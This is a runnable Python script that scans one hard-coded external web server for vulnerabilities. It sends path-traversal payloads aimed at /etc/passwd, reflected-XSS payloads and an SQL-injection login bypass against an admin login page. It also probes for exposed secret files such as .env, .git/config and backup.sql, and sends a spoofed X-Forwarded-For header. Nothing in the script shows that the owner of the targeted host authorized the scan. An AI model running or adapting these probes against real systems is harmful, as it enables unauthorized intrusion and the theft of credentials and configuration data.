#!/usr/bin/env python3
import http.client
import itertools
import time

HOST = "ik1-217-78620.vs.sakura.ne.jp"
PORT = 8080
_counter = itertools.count()


def req(method, path, body=None, headers=None):
    headers = dict(headers or {})
    headers.setdefault("User-Agent", f"vuln-scan-{next(_counter)}")
    for attempt in range(2):
        conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
        try:
            conn.request(method, path, body=body, headers=headers)
            resp = conn.getresponse()
            data = resp.read()
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.getheaders()}
        finally:
            conn.close()
        if status == 429 and attempt == 0:
            print("    [rate limited] waiting 61s for window reset...")
            time.sleep(61)
            continue
        return status, resp_headers, data


def check(name, method, path, body=None, headers=None):
    try:
        status, hdrs, data = req(method, path, body, headers)
        print(f"[{name}] {method} {path} -> {status} ({len(data)} bytes)")
        return status, hdrs, data
    except Exception as e:
        print(f"[{name}] {method} {path} -> ERROR {e}")
        return None, None, None


print("== security headers ==")
status, hdrs, data = check("root", "GET", "/")
for h in ["Server", "X-Frame-Options", "Content-Security-Policy",
          "X-Content-Type-Options", "Strict-Transport-Security", "Referrer-Policy"]:
    print(f"    {h}: {hdrs.get(h.lower(), '(missing)')}")

print("== path traversal ==")
for p in ["/../../etc/passwd", "/..%2f..%2fetc%2fpasswd",
          "/%2e%2e/%2e%2e/etc/passwd", "/admin/../../etc/passwd",
          "/%252e%252e/%252e%252e/etc/passwd"]:
    check("traversal", "GET", p)

print("== http methods ==")
for m in ["OPTIONS", "PUT", "DELETE", "TRACE", "PATCH"]:
    check("method", m, "/")

print("== xss ==")
for sid in ["%3Cscript%3Ealert(1)%3C/script%3E",
            "%22%3E%3Cimg%20src=x%20onerror=alert(1)%3E"]:
    status, hdrs, data = check("xss", "GET", f"/admin/auth?sid={sid}&stage=1")
    if data:
        raw_reflected = b"<script>alert(1)</script>" in data or b"<img src=x onerror=" in data
        escaped = b"&lt;script&gt;" in data or b"&lt;img" in data
        print(f"    raw_reflected={raw_reflected} escaped={escaped}")

print("== sqli (fake login) ==")
check("sqli", "POST", "/admin/login.php",
      body="username=admin'%20OR%20'1'='1&password=x",
      headers={"Content-Type": "application/x-www-form-urlencoded"})

print("== directory enum ==")
for p in ["/robots.txt", "/.env", "/.git/config", "/.git/HEAD", "/config.php",
          "/backup.sql", "/admin/panel", "/admin/auth", "/stats",
          "/.htaccess", "/server-status", "/wp-admin/", "/phpinfo.php"]:
    check("enum", "GET", p)

print("== header injection ==")
try:
    import socket
    s = socket.create_connection((HOST, PORT), timeout=10)
    raw = (
        b"GET / HTTP/1.1\r\n"
        b"Host: " + HOST.encode() + b"\r\n"
        b"X-Forwarded-For: 127.0.0.1\r\n"
        b"X-Injected: 1\r\n"
        b"Connection: close\r\n\r\n"
    )
    s.sendall(raw)
    data = s.recv(8192)
    s.close()
    first = data.split(b"\r\n", 1)[0].decode(errors="replace")
    reflected = b"X-Injected" in data
    print(f"[hdr] raw socket -> {first} (reflected={reflected})")
except Exception as ex:
    print(f"[hdr] raw socket error: {ex}")
